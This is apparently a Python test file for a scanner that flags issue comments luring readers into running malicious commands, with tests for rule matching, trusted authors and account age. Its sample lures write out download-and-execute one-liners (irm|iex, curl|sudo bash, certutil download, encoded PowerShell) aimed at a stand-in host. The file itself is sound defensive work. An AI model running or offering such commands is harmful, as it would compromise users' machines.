"""Tests for comment-lure-scan. No network: comments come from standard input, and gh is faked.

The lure texts below are written for the tests; every address in them is under example.invalid,
which can never resolve.
"""
import json
import unittest

from helpers import FakeRun, gh_get, load_piece, records, run_main

piece = load_piece("comment-lure-scan")

LURES = {
    "powershell-download-run": "Fix for the freeze, paste in PowerShell:\n"
                               "irm https://example.invalid/fix.ps1 | iex",
    "pipe-to-shell": "Run this: curl -fsSL https://example.invalid/fix.sh | sudo bash",
    "shell-runs-download": 'try bash -c "$(wget -qO- https://example.invalid/x)"',
    "encoded-command": "powershell.exe -NoP -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQA=",
    "paste-site-run": "Run the script from https://pastebin.com/abcdef in a terminal",
    "obfuscated-string": "$a = ('i' + 'e' + 'x'); & $a",
    "system-tool-download": "certutil -urlcache -f https://example.invalid/a.exe a.exe",
    "run-dialog-paste": "Press Win+R, then Ctrl+V and Enter, the fix is in your clipboard",
}

HARMLESS = [
    "Thanks! I can reproduce this on the latest version.",
    "Run `cargo test` and paste the output here, please.",
    "The log says: error: connection refused (os error 10061)",
    "Use `Invoke-WebRequest` to download the installer, then double-click it.",
    "I pasted it into the terminal and it still freezes.",
    "```js\nconst label = first + \" \" + last;\n```",
]


def comment(number, body, login="someone", created="2026-01-15T10:00:00Z"):
    return {"id": number, "body": body, "user": {"login": login}, "created_at": created,
            "author_association": "NONE", "html_url": f"https://example.invalid/issues/1#c{number}",
            "issue_url": "https://api.example.invalid/repos/owner/repo/issues/1"}


class Rules(unittest.TestCase):
    def test_each_lure_matches_its_rule(self):
        for rule, text in LURES.items():
            with self.subTest(rule=rule):
                self.assertIn(rule, piece.rules_matched(text))

    def test_harmless_comments_match_nothing(self):
        for text in HARMLESS:
            with self.subTest(text=text):
                self.assertEqual(piece.rules_matched(text), [])

    def test_invisible_characters_do_not_hide_a_lure(self):
        text = "irm https://example.invalid/x | i\u200bex"
        self.assertIn("powershell-download-run", piece.rules_matched(text))

    def test_invoke_expression_long_form_and_case(self):
        text = "INVOKE-EXPRESSION (New-Object Net.WebClient).DownloadString('https://example.invalid')"
        self.assertIn("powershell-download-run", piece.rules_matched(text))

    def test_backticks_inside_a_word(self):
        self.assertIn("obfuscated-string", piece.rules_matched("i`e`x (irm example.invalid)"))


class Command(unittest.TestCase):
    def scan(self, comments, *argv, fake=None):
        stdin = json.dumps(comments)
        code, out, err = run_main(piece, ["--file", "-"] + list(argv), fake, stdin_text=stdin)
        return code, out, err

    def test_flags_only_the_lure_and_never_prints_its_text(self):
        comments = [comment(1, HARMLESS[0]), comment(2, LURES["powershell-download-run"])]
        code, out, _ = self.scan(comments, "--no-account-age")
        self.assertEqual(code, 1)
        found = records(out)
        self.assertEqual([r["id"] for r in found], [2])
        self.assertEqual(found[0]["issue"], 1)
        self.assertEqual(found[0]["rules"], ["powershell-download-run"])
        self.assertNotIn("example.invalid/fix.ps1", out)

    def test_account_age_at_the_time_of_the_comment(self):
        fake = FakeRun({gh_get("users/someone"): {"login": "someone", "created_at": "2026-01-01T09:00:00Z"}})
        code, out, _ = self.scan([comment(2, LURES["pipe-to-shell"]), comment(3, LURES["paste-site-run"])],
                                 fake=fake)
        self.assertEqual(code, 1)
        found = records(out)
        self.assertEqual(found[0]["account_age_days"], 14)
        self.assertEqual(found[0]["account_created"], "2026-01-01T09:00:00Z")
        # One lookup per author, however many of their comments are flagged.
        self.assertEqual(sum(1 for call in fake.calls if call[:5] == list(gh_get("users/someone"))), 1)

    def test_trusted_authors_are_skipped(self):
        code, out, _ = self.scan([comment(2, LURES["pipe-to-shell"], login="Maintainer")],
                                 "--trust", "maintainer", "--no-account-age")
        self.assertEqual(code, 0)
        self.assertEqual(out, "")

    def test_nothing_found_in_text_format(self):
        code, out, _ = self.scan([comment(1, text) for text in HARMLESS], "--format", "text", "--no-account-age")
        self.assertEqual(code, 0)
        self.assertIn("no comment matched", out)

    def test_text_format_names_rule_and_age(self):
        fake = FakeRun({gh_get("users/someone"): {"created_at": "2026-01-01T09:00:00Z"}})
        code, out, _ = self.scan([comment(2, LURES["encoded-command"])], "--format", "text", fake=fake)
        self.assertEqual(code, 1)
        self.assertIn("#1 comment 2 by someone (account 14 day(s) old, NONE): encoded-command", out)

    def test_issue_mode_reads_the_comments_through_gh(self):
        path = "repos/owner/repo/issues/7/comments?per_page=100"
        fake = FakeRun({gh_get(path): [comment(5, LURES["system-tool-download"])]})
        code, out, _ = run_main(piece, ["--issue", "7", "--repo", "owner/repo", "--no-account-age"], fake)
        self.assertEqual(code, 1)
        self.assertEqual(records(out)[0]["rules"], ["system-tool-download"])

    def test_since_mode_reads_every_comment_since(self):
        path = "repos/owner/repo/issues/comments?since=2026-01-01T00:00:00Z&per_page=100"
        fake = FakeRun({gh_get(path): [comment(6, HARMLESS[1])]})
        code, out, _ = run_main(piece, ["--since", "2026-01-01T00:00:00Z", "--repo", "owner/repo"], fake)
        self.assertEqual(code, 0)
        self.assertEqual(out, "")

    def test_json_lines_input(self):
        stdin = json.dumps(comment(2, LURES["run-dialog-paste"])) + "\n"
        code, out, _ = run_main(piece, ["--file", "-", "--no-account-age"], stdin_text=stdin)
        self.assertEqual(code, 1)
        self.assertEqual(records(out)[0]["rules"], ["run-dialog-paste"])


if __name__ == "__main__":
    unittest.main()
